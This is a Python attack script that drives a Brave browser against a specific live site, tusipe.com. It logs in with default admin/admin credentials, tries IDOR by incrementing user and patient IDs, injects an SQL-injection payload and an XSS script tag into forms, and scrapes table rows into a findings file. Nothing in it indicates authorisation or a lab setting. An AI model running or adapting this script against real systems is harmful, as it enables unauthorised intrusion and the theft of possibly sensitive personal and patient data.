"""
TUSIPE POST-AUTH EXPLOITATION
Login con admin/admin y buscar vulnerabilidades autenticadas
"""
import sys, io, time, json, os, subprocess, re
from datetime import datetime

sys.stdout = io.TextIOWrapper(sys.stdout.buffer, encoding='utf-8')

try:
    from DrissionPage import ChromiumPage, ChromiumOptions
except:
    print("DrissionPage missing"); sys.exit(1)

log_file = 'tusipe_postauth.log'
findings_file = 'tusipe_postauth_findings.json'
screenshot_dir = 'tusipe_postauth_screens'
findings = []
screenshot_count = 0

os.makedirs(screenshot_dir, exist_ok=True)

def log(msg):
    line = f"[{datetime.now().strftime('%H:%M:%S')}] {msg}"
    print(line)
    with open(log_file, 'a', encoding='utf-8') as f:
        f.write(line + '\n')

def screenshot(page, desc):
    global screenshot_count
    screenshot_count += 1
    filename = f"{screenshot_count:03d}_{desc}.png"
    filepath = os.path.join(screenshot_dir, filename)
    try:
        page.get_screenshot(path=filepath)
        log(f"  📸 {filename}")
    except:
        pass

def finding(ftype, detail, evidence=''):
    findings.append({
        'type': ftype, 'detail': detail, 'evidence': evidence,
        'timestamp': datetime.now().isoformat()
    })
    log(f"  ✅ {ftype}: {detail}")

def connect():
    if 'brave.exe' not in subprocess.run(['tasklist'], capture_output=True, text=True).stdout:
        return None
    co = ChromiumOptions()
    co.set_browser_path(r"C:\Program Files\BraveSoftware\Brave-Browser\Application\brave.exe")
    return ChromiumPage(addr_or_opts=co)

log("="*70)
log("🔥 TUSIPE POST-AUTH EXPLOITATION")
log("="*70)

page = connect()
if not page:
    log("ERROR: Brave not found"); sys.exit(1)

log("✅ Connected")

# LOGIN
log("\n[1] Logging in with admin/admin...")
page.get('https://www.tusipe.com/', timeout=15)
time.sleep(2)
screenshot(page, "login_page")

# Fill login form
page.run_js('''
    var u = document.querySelector('input[type="text"], input[name*="user"]');
    var p = document.querySelector('input[type="password"]');
    if (u && p) {
        u.value = "admin";
        p.value = "admin";
        var btn = document.querySelector('button[type="submit"], input[type="submit"]');
        if (btn) btn.click();
    }
''')

time.sleep(3)
screenshot(page, "after_login")

current_url = page.url
log(f"  Post-login URL: {current_url}")

if 'login' not in current_url.lower():
    log("  ✅ LOGIN SUCCESSFUL!")
    finding('AUTH_SUCCESS', 'Logged in with admin/admin', current_url)
else:
    log("  ❌ Login failed")
    sys.exit(1)

# EXPLORE DASHBOARD
log("\n[2] Exploring dashboard...")

# Get page title and visible text
page_info = page.run_js('''
    (function() {
        return {
            title: document.title,
            url: window.location.href,
            links: Array.from(document.querySelectorAll('a')).slice(0, 20).map(a => ({
                text: a.textContent.trim().substring(0, 50),
                href: a.href
            })),
            forms: document.querySelectorAll('form').length
        };
    })()
''')

if page_info:
    log(f"  Title: {page_info.get('title')}")
    log(f"  Forms: {page_info.get('forms')}")
    log(f"\n  Links found:")
    for link in page_info.get('links', [])[:10]:
        log(f"    - {link['text'][:40]} -> {link['href'][:60]}")
    
    finding('DASHBOARD_ACCESSED', f"Dashboard tiene {page_info.get('forms')} forms")

# IDOR TESTING
log("\n[3] Testing IDOR...")

# Look for IDs in URL
url_ids = re.findall(r'[?&]p_(?:id|user|patient)=(\d+)', current_url)
if url_ids:
    log(f"  IDs found in URL: {url_ids}")
    
    # Try modifying IDs
    for id_val in url_ids[:3]:
        test_id = str(int(id_val) + 1)
        test_url = current_url.replace(f'={id_val}', f'={test_id}')
        
        log(f"\n  Testing ID: {id_val} -> {test_id}")
        page.get(test_url, timeout=10)
        time.sleep(2)
        
        title = page.run_js('document.title')
        if '404' not in title and '403' not in title and 'error' not in title.lower():
            log(f"    ✅ IDOR: Access to ID {test_id}")
            finding('IDOR', f'Accessed unauthorized ID: {test_id}', test_url)
            screenshot(page, f"idor_{test_id}")

# SQL INJECTION in forms
log("\n[4] Testing SQL Injection in forms...")

# Find all text inputs
inputs = page.run_js('''
    (function() {
        var inputs = document.querySelectorAll('input[type="text"], input[type="search"], textarea');
        var result = [];
        for (var i = 0; i < Math.min(inputs.length, 5); i++) {
            result.push({
                name: inputs[i].name || '',
                id: inputs[i].id || '',
                type: inputs[i].type
            });
        }
        return result;
    })()
''')

if inputs:
    log(f"  Found {len(inputs)} text inputs")
    
    sql_payload = "' OR '1'='1'--"
    
    for inp in inputs[:3]:
        selector = f'#{inp["id"]}' if inp['id'] else f'[name="{inp["name"]}"]'
        
        log(f"\n  Testing input: {inp['name'] or inp['id']}")
        
        # Inject SQL payload
        page.run_js(f'''
            var el = document.querySelector('{selector}');
            if (el) el.value = "{sql_payload}";
        ''')
        
        # Submit form
        page.run_js('''
            var form = document.querySelector('form');
            if (form) form.submit();
        ''')
        
        time.sleep(2)
        
        # Check for SQL errors
        html = page.html.lower()
        if 'oracle' in html or 'sql' in html or 'syntax' in html:
            log(f"    ✅ SQL ERROR EXPOSED!")
            finding('SQL_INJECTION', f'SQL error in input: {inp["name"]}', sql_payload)
            screenshot(page, f"sqli_{inp['name']}")

# XSS TESTING
log("\n[5] Testing XSS in inputs...")

xss_payload = '<script>alert(1)</script>'

for inp in inputs[:2]:
    selector = f'#{inp["id"]}' if inp['id'] else f'[name="{inp["name"]}"]'
    
    log(f"\n  Testing XSS: {inp['name'] or inp['id']}")
    
    page.run_js(f'''
        var el = document.querySelector('{selector}');
        if (el) el.value = "{xss_payload}";
    ''')
    
    page.run_js('''
        var form = document.querySelector('form');
        if (form) form.submit();
    ''')
    
    time.sleep(2)
    
    if xss_payload in page.html:
        log(f"    ✅ XSS payload reflected!")
        finding('XSS', f'XSS in input: {inp["name"]}', xss_payload)

# DATA EXTRACTION
log("\n[6] Extracting visible data...")

# Get table data
table_data = page.run_js('''
    (function() {
        var tables = document.querySelectorAll('table');
        var result = {tables: tables.length, rows: []};
        
        if (tables.length > 0) {
            var rows = tables[0].querySelectorAll('tr');
            for (var i = 0; i < Math.min(rows.length, 5); i++) {
                var cells = rows[i].querySelectorAll('td, th');
                var rowData = [];
                for (var j = 0; j < cells.length; j++) {
                    rowData.push(cells[j].textContent.trim().substring(0, 30));
                }
                result.rows.push(rowData);
            }
        }
        
        return result;
    })()
''')

if table_data and table_data.get('tables') > 0:
    log(f"  Found {table_data['tables']} tables")
    log(f"  Sample data:")
    for row in table_data['rows'][:5]:
        log(f"    {row}")
    
    finding('DATA_EXTRACTION', f'Extracted {len(table_data["rows"])} rows from table')
    screenshot(page, "data_table")

# REPORT
log("\n" + "="*70)
log("📊 POST-AUTH EXPLOITATION REPORT")
log("="*70)
log(f"\nFindings: {len(findings)}")
log(f"Screenshots: {screenshot_count}")

if findings:
    log("\n✅ FINDINGS:")
    for i, f in enumerate(findings, 1):
        log(f"\n  #{i}: {f['type']}")
        log(f"      {f['detail']}")
    
    with open(findings_file, 'w') as ff:
        json.dump(findings, ff, indent=2)
    
    log(f"\n💾 SAVED: {findings_file}")
else:
    log("\n  No findings")

log(f"\n💾 Log: {log_file}")
log(f"📸 Screenshots: {screenshot_dir}/")
log("="*70)
